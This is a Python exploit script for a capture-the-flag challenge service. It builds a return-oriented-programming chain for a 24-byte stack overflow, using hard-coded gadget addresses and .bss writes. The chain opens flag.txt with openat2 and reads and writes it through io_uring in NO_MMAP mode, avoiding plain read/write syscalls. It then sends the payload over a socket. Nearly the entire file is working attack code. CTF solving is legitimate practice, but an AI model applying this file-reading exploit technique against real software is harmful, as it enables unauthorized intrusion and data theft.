#!/usr/bin/env python3
# elite_ball_knowledge — full ORW built on the diag-proven NO_MMAP primitive.
#
# Ground truth on elijah-balls.chal.zip:32267 (new deploy):
#   - BOF offset 24, no canary (loop oracle hangs).
#   - IORING_SETUP_NO_MMAP WORKS (elfwrite oracle returned the ELF header).
#   - NO_SQARRAY path (the other solve script) returned 0 bytes -> use classic sq_array.
#
# Chain: close_range(3,-1,0) -> openat2(AT_FDCWD,"flag.txt",&how,24)=fd3
#        -> io_uring_setup(4,&params)=fd4 (NO_MMAP, rings/sqes in .bss)
#        -> SQE0 READ(fd3, BUF, 0x100) IOSQE_IO_HARDLINK -> SQE1 WRITE(fd1, BUF, 0x100)
#        -> io_uring_enter(fd4, submit=2, min_complete=2, GETEVENTS) -> exit_group.
import os, sys, struct, socket, argparse
p64 = lambda x: struct.pack("<Q", x & 0xFFFFFFFFFFFFFFFF)

# --- gadgets (proven by diag.py elfwrite) ---
POP_RDI=0x403873; POP_RSI=0x4023e8; POP_RDX_RBX=0x48d1cb; POP_RAX=0x425d4c
POP_R10=0x42a995; ZERO_R8=0x480e34; SYSCALL=0x422726; WRITE_RSI_RAX=0x459545
READABLE=0x400100; JUNK=0x4e4000

# --- .bss layout (page-aligned where required) ---
RINGS=0x4e4000      # SQ ring hdr + sq_array + CQ ring  -> cq_off.user_addr
SQES =0x4e5000      # SQE array                          -> sq_off.user_addr
PARAMS=0x4e6800     # struct io_uring_params
BUF  =0x4e7000      # flag lands here (READ dst = WRITE src)
HOW  =0x4e7300      # struct open_how (24 bytes, zero -> O_RDONLY)
PATH =0x4e7400      # NUL-terminated path

# --- syscalls / constants ---
NR_close_range=436; NR_openat2=437; NR_setup=425; NR_enter=426; NR_exit_group=231
AT_FDCWD=-100
NO_MMAP=0x4000
GETEVENTS=1
HARDLINK=1<<3       # IOSQE_IO_HARDLINK
OP_READ=22; OP_WRITE=23

def w(addr, val):
    return p64(POP_RSI)+p64(addr)+p64(POP_RAX)+p64(val)+p64(WRITE_RSI_RAX)

def set_r10(v):
    # pop r10 gadget needs rax -> readable mem first (does add al,[rax]).
    return p64(POP_RAX)+p64(READABLE)+p64(POP_R10)+p64(v)

def sc(nr, rdi=None, rsi=None, rdx=None, r10=None, zero_r8=False):
    c=b""
    if zero_r8:        c+=p64(ZERO_R8)
    if rdi is not None:c+=p64(POP_RDI)+p64(rdi)
    if rsi is not None:c+=p64(POP_RSI)+p64(rsi)
    if rdx is not None:c+=p64(POP_RDX_RBX)+p64(rdx)+p64(JUNK)
    if r10 is not None:c+=set_r10(r10)
    c+=p64(POP_RAX)+p64(nr)+p64(SYSCALL)
    return c

def sqe0_qword(opcode, flags, fd):
    return (opcode & 0xff) | ((flags & 0xff) << 8) | ((fd & 0xffffffff) << 32)

def build(path=b"flag.txt"):
    assert len(path) <= 8, "path > 8 bytes needs multi-qword write; extend if needed"
    rop  = b""
    # path string into .bss (NUL comes from zero .bss after it)
    rop += w(PATH, int.from_bytes(path, "little"))
    # io_uring_params: flags, sq_off.user_addr, cq_off.user_addr
    rop += w(PARAMS+0x08, NO_MMAP)
    rop += w(PARAMS+0x48, SQES)
    rop += w(PARAMS+0x70, RINGS)
    # predictable fds
    rop += sc(NR_close_range, rdi=3, rsi=0xffffffff, rdx=0)
    # fd3 = open("flag.txt")
    rop += sc(NR_openat2, rdi=AT_FDCWD, rsi=PATH, rdx=HOW, r10=24)
    # fd4 = io_uring_setup(4, &params)
    rop += sc(NR_setup, rdi=4, rsi=PARAMS)
    # SQE0: READ(fd3, BUF, 0x100) hardlinked to next
    rop += w(SQES+0x00, sqe0_qword(OP_READ, HARDLINK, 3))
    rop += w(SQES+0x10, BUF)
    rop += w(SQES+0x18, 0x100)
    # SQE1: WRITE(fd1, BUF, 0x100)
    rop += w(SQES+0x40, sqe0_qword(OP_WRITE, 0, 1))
    rop += w(SQES+0x50, BUF)
    rop += w(SQES+0x58, 0x100)
    # sq_array[0]=0, sq_array[1]=1  (array at RINGS+0xc0, per diag)
    rop += w(RINGS+0xc0, (1 << 32) | 0)
    # SQ head=0, tail=2 via RINGS+0x00 qword -> preserves sq_ring_mask at +0x08
    rop += w(RINGS+0x00, (2 << 32) | 0)
    # submit + wait for both completions
    rop += sc(NR_enter, rdi=4, rsi=2, rdx=2, r10=GETEVENTS, zero_r8=True)
    rop += sc(NR_exit_group, rdi=0)
    pl = b"A"*16 + p64(JUNK) + rop
    assert b"\n" not in pl, "payload contains newline (fgets would truncate)"
    return pl

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--host", default=os.environ.get("EBK_HOST","elijah-balls.chal.zip"))
    ap.add_argument("--port", type=int, default=int(os.environ.get("EBK_PORT","32267")))
    ap.add_argument("--path", default="flag.txt")
    ap.add_argument("--timeout", type=float, default=12.0)
    args=ap.parse_args()
    pl=build(args.path.encode())
    print(f"[*] {args.host}:{args.port} path={args.path!r} payload={len(pl)}B", file=sys.stderr)
    s=socket.create_connection((args.host,args.port),timeout=args.timeout)
    s.sendall(pl + b"\n")          # pwn.red/jail PTY: fgets needs a newline
    s.settimeout(args.timeout)
    data=b""
    try:
        while True:
            c=s.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    s.close()
    sys.stderr.write(f"[*] recv {len(data)} bytes\n")
    sys.stdout.buffer.write(data)
    sys.stdout.buffer.flush()

if __name__=="__main__":
    main()
